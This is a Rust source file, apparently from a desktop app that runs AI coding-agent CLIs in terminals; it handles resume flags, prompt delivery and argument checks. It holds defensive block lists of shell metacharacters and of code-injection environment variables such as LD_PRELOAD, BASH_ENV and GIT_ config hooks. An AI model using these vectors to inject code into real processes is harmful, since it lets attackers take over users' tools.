use portable_pty::{native_pty_system, Child, CommandBuilder, PtyPair, PtySize};
use serde::{Deserialize, Serialize};
use std::collections::HashMap;
use std::io::{BufWriter, Read, Write};
use std::thread::JoinHandle;
use tokio::sync::mpsc;
use uuid::Uuid;
use chrono::{DateTime, Utc};
use crate::error_reporter;

const MAX_SESSION_LOG_BYTES: u64 = 32 * 1024 * 1024;
const SESSION_LOG_TRUNCATION_MARKER: &[u8] =
    b"\n[Session log reached 32 MiB; later output was not saved.]\n";

fn create_private_log_file(path: &str) -> std::io::Result<std::fs::File> {
    let mut options = std::fs::OpenOptions::new();
    options.write(true).create_new(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        options.mode(0o600);
    }
    options.open(path)
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct TerminalConfig {
    pub id: String,
    pub label: String,
    pub nickname: Option<String>,
    pub profile_id: Option<String>,
    pub working_directory: String,
    pub claude_args: Vec<String>,
    pub env_vars: HashMap<String, String>,
    pub created_at: DateTime<Utc>,
    pub status: TerminalStatus,
    pub color_tag: Option<String>,
    /// UUID of the Claude Code session this terminal is bound to, if we were
    /// able to detect it after spawn. Persisted with the session-restore row
    /// so the next launch can re-attach the conversation via `--resume <id>`.
    /// `serde(default)` keeps existing rows from older builds deserializable.
    #[serde(default)]
    pub claude_session_id: Option<String>,
    /// Which agent CLI this terminal launched. `#[serde(default)]` so
    /// restored rows from before this field existed migrate to Claude.
    #[serde(default)]
    pub agent: crate::config::AgentKind,
    /// Credentials this terminal was launched with, by id only. Session
    /// restore re-resolves them from the OS store; values are never stored.
    #[serde(default)]
    pub credential_bindings: Vec<crate::config::CredentialBinding>,
    /// Set when the terminal works in a task worktree (New Task flow).
    /// Persisted with session restore so the task survives a restart.
    #[serde(default)]
    pub task: Option<crate::tasks::TaskInfo>,
    /// How a spawn-time initial prompt reached the agent (Race mode). Only
    /// set on the config returned by `create_terminal`; never restored.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub prompt_delivery: Option<PromptDelivery>,
    /// How this terminal is shown: raw CLI, CLI plus insight panel, or the
    /// insight view only. `serde(default)` keeps older rows deserializable.
    #[serde(default)]
    pub view_mode: ViewMode,
    /// Read-only legacy field from builds that had an insight on/off flag.
    /// Never written back; `apply_legacy_view_mode` folds it into `view_mode`.
    #[serde(default, rename = "insight_layer", skip_serializing)]
    pub legacy_insight_layer: bool,
}

/// Per-session view mode.
#[derive(Serialize, Deserialize, Debug, Clone, Copy, PartialEq, Eq, Default)]
#[serde(rename_all = "lowercase")]
pub enum ViewMode {
    #[default]
    Cli,
    Mixed,
    Insight,
}

impl TerminalConfig {
    /// Map the legacy `insight_layer: true` flag to `Mixed` (only when no
    /// explicit mode was set), then clear the legacy flag.
    pub fn apply_legacy_view_mode(&mut self) {
        if self.legacy_insight_layer && self.view_mode == ViewMode::Cli {
            self.view_mode = ViewMode::Mixed;
        }
        self.legacy_insight_layer = false;
    }
}

/// Result of delivering an initial prompt at spawn.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "mode", rename_all = "lowercase")]
pub enum PromptDelivery {
    /// The prompt itself is an argv element.
    Argv,
    /// The prompt was written to `path`; argv carries a short instruction to
    /// read it (too long, or unsafe to pass through `cmd /C`).
    File { path: String },
    /// Not delivered: the frontend stages it in the prompt editor instead.
    Staged,
}

/// A prompt delivered at spawn is the first input the session sees, so the
/// session-id detector must treat it as recent input (it only binds a session
/// file when `last_input_at` is within its window). A staged prompt was not
/// sent, so it does not count.
/// Receiver port for the pending-question hook, or None when this spawn must
/// not get `--settings`: only Claude terminals, only when the receiver is up,
/// and never when the user passes their own `--settings` (a second flag would
/// replace theirs).
fn question_hook_port_for(
    kind: &crate::config::AgentKind,
    claude_args: &[String],
    port: Option<u16>,
) -> Option<u16> {
    match port {
        Some(p)
            if *kind == crate::config::AgentKind::Claude
                && !crate::question_hook::user_sets_settings(claude_args) =>
        {
            Some(p)
        }
        _ => None,
    }
}

fn initial_input_at(delivery: &Option<PromptDelivery>) -> Option<std::time::Instant> {
    match delivery {
        Some(PromptDelivery::Argv) | Some(PromptDelivery::File { .. }) => Some(std::time::Instant::now()),
        _ => None,
    }
}

/// Longest prompt passed inline. `cmd /C` command lines cap at 8191 chars
/// in total, so Windows leaves generous room for the binary and other args.
const MAX_INLINE_PROMPT_WINDOWS: usize = 2_000;
const MAX_INLINE_PROMPT_UNIX: usize = 32_000;

/// Characters `cmd.exe` interprets even inside the double quotes
/// portable-pty puts around an argument (`%`, `!`, `"` toggling the quote
/// state), or that are special when an argument ends up unquoted, plus
/// anything that would end the command line (newlines). An argument free of
/// all of these reaches the program unchanged through `cmd /C`, and again
/// through an npm `.cmd` shim's `%*` re-parse.
pub(crate) const CMD_UNSAFE: &[char] = &['"', '%', '!', '^', '&', '|', '<', '>', '(', ')', '\r', '\n'];

/// True when `arg` passes through `cmd /C` (and portable-pty's MSVCRT
/// quoting) byte for byte.
pub(crate) fn is_cmd_safe(arg: &str) -> bool {
    !arg.is_empty() && !arg.contains(CMD_UNSAFE) && !arg.chars().any(char::is_control)
}

/// True when single-quoting `arg` for `$SHELL -lc` is inert in every allowed
/// shell. bash/zsh/sh treat everything inside '...' literally, but fish
/// still honours `\'` and `\\` there, so an arg with a quote or backslash
/// could end the quoted string early under fish.
pub(crate) fn is_posix_quote_safe(arg: &str) -> bool {
    !arg.is_empty() && !arg.contains(['\'', '\\', '\0'])
}

fn prompt_argv(cap: &crate::agents::InitialPrompt, text: &str) -> Vec<String> {
    use crate::agents::InitialPrompt;
    match cap {
        InitialPrompt::Positional => vec![text.to_string()],
        InitialPrompt::Flag(flag) => vec![flag.clone(), text.to_string()],
        InitialPrompt::FlagEquals(flag) => vec![format!("{flag}={text}")],
    }
}

/// Render the argv that delivers `prompt` to an agent with capability
/// `cap`. Inline when it is short, multi-word (a single word could be taken
/// as a subcommand such as `claude update`), does not start with `-` (would
/// parse as a flag) and survives the spawn shell unchanged (`cmd`-safe on
/// Windows, no `'` or `\` on Unix, for fish). Otherwise the prompt is
/// written to a file through `write_file` and argv carries an instruction to
/// read it. Returns `Staged` (no args) when even that instruction cannot be
/// passed safely.
pub(crate) fn render_initial_prompt(
    cap: &crate::agents::InitialPrompt,
    prompt: &str,
    windows: bool,
    write_file: impl FnOnce(&str) -> Result<String, String>,
) -> Result<(Vec<String>, PromptDelivery), String> {
    let text = prompt.trim();
    if text.is_empty() {
        return Ok((Vec::new(), PromptDelivery::Staged));
    }
    let max = if windows { MAX_INLINE_PROMPT_WINDOWS } else { MAX_INLINE_PROMPT_UNIX };
    let inline_ok = text.chars().count() <= max
        && !text.starts_with('-')
        && text.contains(char::is_whitespace)
        && !text.contains('\0');
    // Every rendered argument (the flag of a custom template included, which
    // only passed the generic metacharacter rule) must reach the agent
    // unchanged through the spawn shell; anything else falls back to the
    // prompt file, and failing that to staging.
    let arg_safe = |a: &String| if windows { is_cmd_safe(a) } else { is_posix_quote_safe(a) };
    let all_safe = |args: &[String]| args.iter().all(arg_safe);
    if inline_ok {
        let args = prompt_argv(cap, text);
        if all_safe(&args) {
            return Ok((args, PromptDelivery::Argv));
        }
    }
    let path = write_file(text)?;
    let instruction = format!("Read the task description in {path} and complete it.");
    let args = prompt_argv(cap, &instruction);
    if !all_safe(&args) {
        return Ok((Vec::new(), PromptDelivery::Staged));
    }
    Ok((args, PromptDelivery::File { path }))
}

/// Per-user folder for prompt files: the app data dir (same per-instance
/// naming as the database), never the shared system temp dir, where another
/// local user could pre-create the folder or a symlink and read or swap a
/// prompt before the agent reads it.
fn prompt_dir() -> Result<std::path::PathBuf, String> {
    let app_name = format!("ClaudeTerminal{}", crate::instance_suffix());
    let base = directories::ProjectDirs::from("com", "claudeterminal", &app_name)
        .ok_or("Failed to get project directories")?
        .data_dir()
        .to_path_buf();
    Ok(base.join("race-prompts"))
}

/// Write a prompt to `<app data>/race-prompts/<uuid>.md` (outside every
/// worktree, so it never shows up as a change). Files older than a week are
/// cleaned up on the way.
pub(crate) fn write_prompt_file(text: &str) -> Result<String, String> {
    write_prompt_file_in(&prompt_dir()?, text)
}

pub(crate) fn write_prompt_file_in(dir: &std::path::Path, text: &str) -> Result<String, String> {
    std::fs::create_dir_all(dir).map_err(|e| format!("Cannot create {}: {e}", dir.display()))?;
    if let Ok(entries) = std::fs::read_dir(dir) {
        let week = std::time::Duration::from_secs(7 * 24 * 3600);
        for entry in entries.flatten() {
            let old = entry
                .metadata()
                .and_then(|m| m.modified())
                .ok()
                .and_then(|t| t.elapsed().ok())
                .is_some_and(|age| age > week);
            if old {
                let _ = std::fs::remove_file(entry.path());
            }
        }
    }
    let path = dir.join(format!("{}.md", Uuid::new_v4()));
    // create_new: never follow or reuse an existing file or symlink.
    let mut opts = std::fs::OpenOptions::new();
    opts.write(true).create_new(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        opts.mode(0o600);
    }
    let mut file = opts
        .open(&path)
        .map_err(|e| format!("Cannot write {}: {e}", path.display()))?;
    file.write_all(text.as_bytes())
        .map_err(|e| format!("Cannot write {}: {e}", path.display()))?;
    Ok(path.to_string_lossy().to_string())
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
pub enum TerminalStatus {
    Running,
    Idle,
    Error,
    Stopped,
}

/// True when a PTY read error is just the normal teardown of a closing terminal
/// rather than a genuine mid-session failure. On Windows, killing the child (see
/// `close`) or the user exiting tears the pipe down and surfaces as a broken-pipe
/// / invalid-handle error on the reader's next read instead of a clean EOF. We
/// treat those as EOF: break quietly, without an error banner or telemetry.
fn is_benign_close_error(e: &std::io::Error) -> bool {
    use std::io::ErrorKind;
    if matches!(e.kind(), ErrorKind::BrokenPipe | ErrorKind::UnexpectedEof) {
        return true;
    }
    // Windows: ERROR_INVALID_HANDLE (6), ERROR_BROKEN_PIPE (109),
    // ERROR_NO_DATA / "pipe is being closed" (232).
    matches!(e.raw_os_error(), Some(6) | Some(109) | Some(232))
}

/// Resolve the binary + arg list for a resolved agent spec. Args are cloned
/// so callers keep ownership of the original vec.
pub fn build_agent_command(spec: &crate::agents::AgentSpec, args: &[String]) -> (String, Vec<String>) {
    (spec.binary.clone(), args.to_vec())
}

/// Apply the per-agent process environment. `_spec` is the hook for any
/// future agent-specific defaults; there are none today (see below).
/// The args editors take one argument per line, so `--model claude-opus-5-5`
/// typed on one line used to reach the CLI as a single argv entry the agent
/// cannot parse. A line that starts with `-` and holds whitespace before any
/// `=` is split once into flag and value; the value keeps its inner spaces.
/// Quotes are rejected by validation anyway, so a flag token can never
/// legitimately contain a space. Other lines (bare values, `--flag=a b`)
/// pass through unchanged.
pub(crate) fn split_flag_value_lines(args: Vec<String>) -> Vec<String> {
    let mut out = Vec::with_capacity(args.len());
    for arg in args {
        let trimmed = arg.trim();
        let split = trimmed
            .starts_with('-')
            .then(|| trimmed.split_once(char::is_whitespace))
            .flatten()
            .filter(|(flag, _)| !flag.contains('='));
        match split {
            Some((flag, value)) => {
                out.push(flag.to_string());
                let value = value.trim();
                if !value.is_empty() {
                    out.push(value.to_string());
                }
            }
            None => out.push(arg),
        }
    }
    out
}

fn configure_agent_environment(
    cmd: &mut CommandBuilder,
    _spec: &crate::agents::AgentSpec,
    env_vars: &HashMap<String, String>,
) {
    // Do NOT pick Claude's renderer here. v1.33.6 forced
    // `CLAUDE_CODE_NO_FLICKER=0` so the conversation lived in xterm's native
    // scrollback, but Claude Code only enables terminal mouse reporting in its
    // fullscreen renderer (click-to-select in permission prompts, /model,
    // /config: Claude Code 2.1.187+). The override silently turned every
    // mouse click into a no-op (#70). Claude's own default wins; the user can
    // still opt into native scrollback with a profile env value of
    // `CLAUDE_CODE_NO_FLICKER=0`, and terminalScrollbar.ts hides its thumb
    // while an alternate-screen application owns the history.
    for key in PARENT_SESSION_VARS {
        cmd.env_remove(key);
    }
    apply_utf8_locale(cmd, env_vars);
    for (key, value) in env_vars {
        cmd.env(key, value);
    }
}

/// macOS hands an app launched from Finder or the Dock no locale variables,
/// and a login shell does not add any (Terminal.app and iTerm set `LANG`
/// themselves). Without one, `pbcopy` / `pbpaste` - which Claude Code uses to
/// copy and paste - read and write text as MacRoman, so "données" comes back
/// as "donn√©es". Like Terminal.app, give the session `LANG=<system
/// locale>.UTF-8` when neither Agentrium's environment nor the profile sets
/// `LANG`, `LC_ALL` or `LC_CTYPE`. No-op on other platforms.
fn apply_utf8_locale(cmd: &mut CommandBuilder, env_vars: &HashMap<String, String>) {
    #[cfg(target_os = "macos")]
    {
        let is_set = |k: &str| env_vars.contains_key(k) || std::env::var_os(k).is_some_and(|v| !v.is_empty());
        if let Some(lang) = utf8_lang_to_set(is_set, macos_system_locale(), |l| {
            std::path::Path::new("/usr/share/locale").join(l).is_dir()
        }) {
            cmd.env("LANG", lang);
        }
    }
    #[cfg(not(target_os = "macos"))]
    let _ = (cmd, env_vars);
}

/// The macOS UI locale (`AppleLocale`, e.g. `fr_FR` or `en_GB@rg=frzzzz`),
/// read once per run.
#[cfg(target_os = "macos")]
fn macos_system_locale() -> Option<&'static str> {
    static LOCALE: std::sync::OnceLock<Option<String>> = std::sync::OnceLock::new();
    LOCALE
        .get_or_init(|| {
            let out = std::process::Command::new("/usr/bin/defaults")
                .args(["read", "-g", "AppleLocale"])
                .output()
                .ok()?;
            out.status.success().then(|| String::from_utf8_lossy(&out.stdout).trim().to_string())
        })
        .as_deref()
}

/// `LANG` value to give a session, or `None` when a locale variable is already
/// set. `system_locale` is the OS UI locale (`fr_FR`, `en_GB@rg=frzzzz`);
/// its `<ll>_<RR>.UTF-8` form is used when `locale_exists` accepts it, else
/// `en_US.UTF-8`.
#[cfg_attr(not(target_os = "macos"), allow(dead_code))]
fn utf8_lang_to_set(
    is_set: impl Fn(&str) -> bool,
    system_locale: Option<&str>,
    locale_exists: impl Fn(&str) -> bool,
) -> Option<String> {
    if ["LC_ALL", "LC_CTYPE", "LANG"].iter().any(|k| is_set(k)) {
        return None;
    }
    let candidate = system_locale
        .map(|l| l.split('@').next().unwrap_or("").trim())
        .filter(|l| {
            let mut parts = l.split('_');
            let (lang, region) = (parts.next().unwrap_or(""), parts.next());
            parts.next().is_none()
                && (2..=3).contains(&lang.len())
                && lang.chars().all(|c| c.is_ascii_lowercase())
                && region.is_some_and(|r| r.len() == 2 && r.chars().all(|c| c.is_ascii_uppercase()))
        })
        .map(|l| format!("{l}.UTF-8"))
        .filter(|l| locale_exists(l));
    Some(candidate.unwrap_or_else(|| "en_US.UTF-8".to_string()))
}

/// Set by a Claude Code session on its tool shells. An Agentrium started from
/// one (`npm run tauri dev` inside Claude Code) passed them on, so every agent
/// ran as that session's child: no transcript under `~/.claude/projects`, and
/// restore's `--continue` then found nothing to reopen.
const PARENT_SESSION_VARS: &[&str] = &[
    "CLAUDECODE",
    "CLAUDE_CODE_ENTRYPOINT",
    "CLAUDE_CODE_CHILD_SESSION",
    "CLAUDE_CODE_CHILD_NOTES_DIR",
    "CLAUDE_CODE_SESSION_ID",
    "CLAUDE_CODE_SESSION_ATTENDED",
    "CLAUDE_CODE_MESSAGING_SOCKET",
    "CLAUDE_CODE_MESSAGING_TOKEN",
    "CLAUDE_PID",
];

/// The bits `create_terminal` injects to open a prior conversation for a
/// given agent. `subcommand` is prepended as the first positional (Codex
/// uses `codex resume <id> ...`). `leading` goes after the subcommand
/// (if any) and before the user's persisted args.
#[derive(Debug, Clone, Default)]
pub(crate) struct ResumeInjection {
    pub subcommand: Option<String>,
    pub leading: Vec<String>,
}

/// Whether the agent's CLI can branch an existing conversation into a new
/// one (Claude `--resume=<id> --fork-session`, Codex `codex fork <id>`).
pub(crate) fn supports_fork(kind: &crate::config::AgentKind) -> bool {
    matches!(kind, crate::config::AgentKind::Claude | crate::config::AgentKind::Codex)
}

/// Compute the resume/continue argv injection for `agent`. Returns an
/// empty injection when neither a session id nor `continue_recent` is set.
/// With `fork` and a session id, Claude and Codex branch the conversation
/// instead of resuming it in place.
pub(crate) fn resume_flags_for(
    spec: &crate::agents::AgentSpec,
    resume_id: Option<&str>,
    continue_recent: bool,
    fork: bool,
) -> ResumeInjection {
    use crate::config::AgentKind;
    match (&spec.kind, resume_id) {
        (AgentKind::Claude, Some(id)) if fork => ResumeInjection {
            subcommand: None,
            leading: vec![format!("--resume={}", id), "--fork-session".to_string()],
        },
        (AgentKind::Codex, Some(id)) if fork => ResumeInjection {
            subcommand: Some("fork".to_string()),
            leading: vec![id.to_string()],
        },
        // Claude: `--resume=<id>` is the only safe binding form because
        // Commander.js parses `--resume <id>` as "open picker" plus a
        // stray positional (see the existing comment we inherited).
        (AgentKind::Claude, Some(id)) => ResumeInjection {
            subcommand: None,
            leading: vec![format!("--resume={}", id)],
        },
        (AgentKind::Claude, None) if continue_recent => ResumeInjection {
            subcommand: None,
            leading: vec!["--continue".to_string()],
        },
        // Codex: subcommand form `codex resume <id>` / `codex resume --last`.
        (AgentKind::Codex, Some(id)) => ResumeInjection {
            subcommand: Some("resume".to_string()),
            leading: vec![id.to_string()],
        },
        (AgentKind::Codex, None) if continue_recent => ResumeInjection {
            subcommand: Some("resume".to_string()),
            leading: vec!["--last".to_string()],
        },
        // Cursor: standard `--resume <id>` / `--continue` (space separator).
        (AgentKind::Cursor, Some(id)) => ResumeInjection {
            subcommand: None,
            leading: vec!["--resume".to_string(), id.to_string()],
        },
        (AgentKind::Cursor, None) if continue_recent => ResumeInjection {
            subcommand: None,
            leading: vec!["--continue".to_string()],
        },
        // Antigravity: `--conversation <id>` / `--continue`.
        (AgentKind::Antigravity, Some(id)) => ResumeInjection {
            subcommand: None,
            leading: vec!["--conversation".to_string(), id.to_string()],
        },
        (AgentKind::Antigravity, None) if continue_recent => ResumeInjection {
            subcommand: None,
            leading: vec!["--continue".to_string()],
        },
        // Custom agents: render the user's template. `{id}` templates need an
        // id; templates without `{id}` are the "continue recent" form and only
        // fire on `continue_recent`. A leading token that is not a flag is a
        // subcommand (Codex-style `resume <id>`).
        (AgentKind::Custom(_), _) => {
            let Some(tpl) = spec.resume_flag.as_deref() else {
                return ResumeInjection::default();
            };
            let has_id = tpl.contains("{id}");
            let rendered = match (has_id, resume_id) {
                (true, Some(id)) => tpl.replace("{id}", id),
                (false, None) if continue_recent => tpl.to_string(),
                _ => return ResumeInjection::default(),
            };
            let mut tokens: Vec<String> = rendered.split_whitespace().map(String::from).collect();
            let subcommand = match tokens.first() {
                Some(first) if !first.starts_with('-') => Some(tokens.remove(0)),
                _ => None,
            };
            ResumeInjection { subcommand, leading: tokens }
        }
        _ => ResumeInjection::default(),
    }
}

/// Called on the blocking pool, never under the global terminal manager lock.
pub fn write_bytes(writer: &mut dyn Write, data: &[u8]) -> std::io::Result<()> {
    writer.write_all(data)?;
    writer.flush()
}

type TerminalWriter = std::sync::Arc<tokio::sync::Mutex<Box<dyn Write + Send>>>;

pub async fn write_terminal(
    manager: &std::sync::Arc<tokio::sync::Mutex<TerminalManager>>,
    id: &str,
    data: Vec<u8>,
) -> Result<(), String> {
    let writer = manager.lock().await.prepare_write(id);
    let Some(writer) = writer else { return Ok(()) };
    // FIFO per terminal. No blocking pipe I/O under the shared manager lock.
    let mut writer = writer.lock_owned().await;
    let result = tokio::task::spawn_blocking(move || write_bytes(&mut **writer, &data))
        .await.map_err(|e| format!("Terminal writer task failed: {}", e))?;
    manager.lock().await.finish_write(id, result)
}

pub struct Terminal {
    pub config: TerminalConfig,
    /// Kept alive to maintain the PTY connection
    pub pty_pair: PtyPair,
    pub writer: TerminalWriter,
    /// The spawned child process. Kept so `close()` can `kill()` it: on Windows
    /// a ConPTY read can block indefinitely after the writer/PTY is dropped, so
    /// relying on EOF alone leaks the reader thread and orphans the process.
    /// Killing the child forces EOF and lets the reader thread exit.
    pub child: Box<dyn Child + Send + Sync>,
    /// Handle to the reader thread for cleanup on close
    pub reader_handle: Option<JoinHandle<()>>,
    /// When this terminal last received user input (any `write()`). The
    /// session-detection watcher only binds a newly-appeared session file to a
    /// terminal that was recently typed in - a Claude session file is created
    /// on a user turn, so an idle terminal can't own a brand-new file.
    pub last_input_at: Option<std::time::Instant>,
}

pub struct TerminalManager {
    pub terminals: HashMap<String, Terminal>,
}

impl TerminalManager {
    pub fn new() -> Self {
        Self {
            terminals: HashMap::new(),
        }
    }

    /// Characters that could enable shell injection when passed through `cmd /C` or `sh -c`
    pub(crate) const SHELL_METACHARACTERS: &'static [char] = &[
        '&', '|', ';', '`', '$', '(', ')', '{', '}', '<', '>', '^', '\n', '\r',
        '\'', '"', '\\', '~', '*', '?', '[', ']', '!', '\t', '#',
    ];

    /// Characters rejected inside a spawn ARGUMENT: `SHELL_METACHARACTERS`
    /// minus `#`. `#` is literal in both spawn paths - cmd.exe never treats it
    /// specially, and the Unix path single-quotes every argument - and real
    /// CLI inputs use it (model ids with an effort suffix such as
    /// `muse/muse-spark-1.3#high`). Binaries, flags, session ids and script
    /// names still use the full `SHELL_METACHARACTERS` list. Mirrored by the
    /// `dangerousPattern` regex in src/components/NewTerminalModal.tsx.
    pub(crate) const ARG_FORBIDDEN: &'static [char] = &[
        '&', '|', ';', '`', '$', '(', ')', '{', '}', '<', '>', '^', '\n', '\r',
        '\'', '"', '\\', '~', '*', '?', '[', ']', '!', '\t',
    ];

    /// Known Claude Code model aliases. Only these values may contain `[`/`]`
    /// (the 1M-context variants use that form: `opus[1m]`, `sonnet[1m]`).
    /// Kept in sync with src/lib/claudeModels.ts - update both together.
    const KNOWN_CLAUDE_MODEL_ALIASES: &'static [&'static str] = &[
        "default", "fable", "opus", "opus[1m]", "opusplan",
        "sonnet", "sonnet[1m]", "haiku",
    ];

    /// Environment variable names that must not be overridden by user profiles
    pub(crate) const BLOCKED_ENV_VARS: &'static [&'static str] = &[
        "PATH", "PATHEXT", "COMSPEC", "SYSTEMROOT", "WINDIR",
        "LD_PRELOAD", "LD_LIBRARY_PATH", "DYLD_INSERT_LIBRARIES", "DYLD_LIBRARY_PATH",
        "NODE_OPTIONS", "NODE_EXTRA_CA_CERTS",
        "ELECTRON_RUN_AS_NODE",
        "HOME", "USERPROFILE", "HOMEDRIVE", "HOMEPATH",
        // Startup hooks that run arbitrary code in the agent's shell or in the
        // tools it spawns (git, python, perl, ruby, node, JVM, .NET).
        "BASH_ENV", "ENV", "PROMPT_COMMAND", "ZDOTDIR",
        "PYTHONSTARTUP", "PYTHONPATH", "PYTHONHOME",
        "PERL5OPT", "PERL5LIB", "RUBYOPT", "RUBYLIB", "NODE_PATH",
        "JAVA_TOOL_OPTIONS", "_JAVA_OPTIONS", "JDK_JAVA_OPTIONS", "DOTNET_STARTUP_HOOKS",
        "SSH_ASKPASS",
    ];

    /// Prefix families blocked alongside `BLOCKED_ENV_VARS`. `GIT_` covers
    /// GIT_SSH_COMMAND, GIT_EXTERNAL_DIFF and the GIT_CONFIG_KEY_n/VALUE_n
    /// injection (e.g. core.fsmonitor); `NPM_CONFIG_` covers npm lifecycle
    /// overrides such as script-shell.
    const BLOCKED_ENV_PREFIXES: &'static [&'static str] = &["GIT_", "NPM_CONFIG_", "LD_", "DYLD_"];

    /// True when a user- or sync-supplied env var must not reach the PTY.
    /// Case-insensitive: Windows env names are, and npm reads `npm_config_*`.
    pub(crate) fn is_blocked_env_name(name: &str) -> bool {
        let upper = name.to_ascii_uppercase();
        Self::BLOCKED_ENV_VARS.iter().any(|b| b.eq_ignore_ascii_case(&upper))
            || Self::BLOCKED_ENV_PREFIXES.iter().any(|p| upper.starts_with(p))
    }

    /// True when the OS can take this pair in a child's environment. A blank
    /// name (an empty row left in the profile's env editor) or a NUL anywhere
    /// makes Windows' CreateProcessW fail the whole spawn with "The parameter
    /// is incorrect" (os error 87), so the terminal never opens. A name with
    /// `=` cannot round-trip either. Such entries are dropped, not sent.
    pub(crate) fn is_spawnable_env(name: &str, value: &str) -> bool {
        !name.trim().is_empty() && !name.contains(['=', '\0']) && !value.contains('\0')
    }

    // The PTY spawn path genuinely needs all of these to avoid an intermediate
    // struct that would just push the complexity elsewhere.
    #[allow(clippy::too_many_arguments)]
    pub fn create_terminal(
        &mut self,
        label: String,
        spec: crate::agents::AgentSpec,
        working_directory: String,
        claude_args: Vec<String>,
        env_vars: HashMap<String, String>,
        secret_env_vars: HashMap<String, String>,
        credential_bindings: Vec<crate::config::CredentialBinding>,
        color_tag: Option<String>,
        nickname: Option<String>,
        tx: mpsc::Sender<(String, Vec<u8>)>,
        log_file_path: Option<String>,
        resume_session_id: Option<String>,
        continue_recent: bool,
        // `http://127.0.0.1:<port>` base of the embedded OTLP receiver, or
        // None when cost tracking is disabled / the receiver failed to start.
        otel_endpoint: Option<String>,
        // Race mode: first prompt delivered through argv (spawn-only, never
        // persisted in `claude_args`, so a restore never re-sends it).
        initial_prompt: Option<String>,
        // Branch `resume_session_id` into a new conversation instead of
        // continuing it. The fork's own id is captured later, so the
        // source id is not persisted on the new config.
        fork: bool,
        // Port of the embedded receiver that answers the Claude Code
        // PreToolUse hook (pending AskUserQuestion), or None when it failed
        // to start. Claude terminals only.
        question_hook_port: Option<u16>,
        // Orchestrate mode: (orchestration id, receiver port) when this
        // terminal is a planner. Claude terminals only.
        planner: Option<(String, u16)>,
        // Opt-in: read Claude's live quota through its status line.
        claude_quota: bool,
    ) -> Result<TerminalConfig, String> {
        let claude_args = split_flag_value_lines(claude_args);
        // Validate claude_args: reject any argument containing shell
        // metacharacters. Narrow exception: bracketed known-model aliases
        // (`sonnet[1m]`, `opus[1m]`) are legitimate Claude CLI inputs and
        // are the only way to reach 1M-context variants. `[` / `]` are
        // still blocked in every other position.
        for (i, arg) in claude_args.iter().enumerate() {
            let prev = if i > 0 { claude_args.get(i - 1).map(|s| s.as_str()) } else { None };
            let bare_known_model = prev == Some("--model")
                && Self::KNOWN_CLAUDE_MODEL_ALIASES.contains(&arg.as_str());
            let eq_known_model = arg.strip_prefix("--model=")
                .map(|v| Self::KNOWN_CLAUDE_MODEL_ALIASES.contains(&v))
                .unwrap_or(false);
            if bare_known_model || eq_known_model {
                continue;
            }
            if arg.contains(Self::ARG_FORBIDDEN) {
                return Err(error_reporter::user_err(format!(
                    "Invalid character in argument: \"{}\". Shell metacharacters are not allowed.",
                    arg
                )));
            }
        }

        // Inject resume flags per-agent. Any injection is spawn-only: the
        // persisted `claude_args` on the config stay untouched so the next
        // restore is free to re-decide which mode to use.
        // Defense-in-depth: any session id must be free of shell metachars.
        if let Some(id) = resume_session_id.as_deref() {
            if id.contains(Self::SHELL_METACHARACTERS) {
                return Err(error_reporter::user_err("Invalid session id"));
            }
        }
        if fork && (resume_session_id.is_none() || !supports_fork(&spec.kind)) {
            return Err(error_reporter::user_err("This agent can't fork a conversation."));
        }
        let injection = resume_flags_for(&spec, resume_session_id.as_deref(), continue_recent, fork);
        let injected_len = injection.subcommand.as_ref().map_or(0, |_| 1) + injection.leading.len();
        let claude_args: Vec<String> = if injected_len > 0 {
            let mut v = Vec::with_capacity(claude_args.len() + injected_len);
            if let Some(sub) = injection.subcommand.clone() { v.push(sub); }
            v.extend(injection.leading.iter().cloned());
            v.extend(claude_args);
            v
        } else {
            claude_args
        };

        // Filter out blocked environment variables
        let safe_env_vars: HashMap<String, String> = env_vars
            .into_iter()
            .filter(|(key, value)| !Self::is_blocked_env_name(key) && Self::is_spawnable_env(key, value))
            .collect();

        let safe_secret_env: HashMap<String, String> = secret_env_vars
            .into_iter()
            .filter(|(key, value)| !Self::is_blocked_env_name(key) && Self::is_spawnable_env(key, value))
            .collect();

        // Generate the id early so it can be injected as an OTel resource
        // attribute (terminal.id) - the receiver routes metrics back by it.
        let id = Uuid::new_v4().to_string();

        let pty_system = native_pty_system();

        let pty_pair = pty_system
            .openpty(PtySize {
                rows: 30,
                cols: 120,
                pixel_width: 0,
                pixel_height: 0,
            })
            .map_err(|e| format!("Failed to open pty: {}", e))?;

        // DIAG(pty-size): trace initial PTY size vs. subsequent xterm resizes to
        // catch the "burn" bug (ghost characters after /clear). Remove after fix.
        eprintln!(
            "[pty-size] {} create id={} cols=120 rows=30 (initial spawn)",
            Utc::now().format("%H:%M:%S%.3f"),
            id
        );

        // Resolve which agent binary to launch. `build_agent_command` returns
        // the binary name and echoes the args back so we can hand them to
        // CommandBuilder platform-appropriately.
        let (agent_binary, mut spawn_args) = build_agent_command(&spec, &claude_args);
        // Pending-question hook: `--settings <private file>` for every Claude
        // terminal (new, resume, fork, continue), appended after validation
        // like the prompt (the path is checked by `question_hook::prepare`).
        // Skipped when the user passes their own `--settings`, which a second
        // flag would replace. The guard revokes the token and deletes the
        // file if this spawn fails before the terminal is registered.
        let mut status_relay_url = None;
        let hook_guard = question_hook_port_for(&spec.kind, &claude_args, question_hook_port)
            .and_then(|port| {
                let status_line = claude_quota
                    .then(|| crate::status_line::setting_for(&working_directory, &safe_env_vars))
                    .flatten();
                crate::question_hook::prepare(&id, port, status_line)
            })
            .map(|hook| {
                spawn_args.extend(hook.args);
                status_relay_url = hook.relay_url;
                hook.guard
            });
        // Planner: `--mcp-config=<private file>` plus the tools' pre-approval,
        // before the positional prompt (`orchestrator.rs` explains the `=`).
        let planner_guard = planner
            .filter(|_| spec.kind == crate::config::AgentKind::Claude)
            .and_then(|(orchestration_id, port)| crate::orchestrator::prepare(&id, &orchestration_id, port))
            .map(|(args, guard)| {
                spawn_args.extend(args);
                guard
            });
        // Appended after validation on purpose: the prompt is free text, and
        // `render_initial_prompt` only inlines it where it is passed through
        // byte for byte (single-quoted on Unix, cmd-safe on Windows).
        let prompt_delivery = match (initial_prompt.as_deref(), spec.initial_prompt.as_ref()) {
            (Some(text), Some(cap)) if !text.trim().is_empty() => {
                let (args, delivery) =
